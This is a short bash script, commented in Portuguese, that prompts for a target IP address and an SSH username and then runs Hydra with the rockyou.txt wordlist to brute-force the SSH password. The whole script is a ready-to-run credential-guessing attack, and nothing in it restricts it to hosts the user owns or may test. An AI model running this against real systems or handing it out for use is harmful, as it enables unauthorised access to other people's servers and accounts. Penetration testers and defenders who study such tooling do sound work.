#!/bin/bash
# DESC: Testa força bruta SSH com wordlist (Hydra)

read -p "IP do alvo: " ip
read -p "Usuário SSH: " user
hydra -l "$user" -P /usr/share/wordlists/rockyou.txt ssh://"$ip"
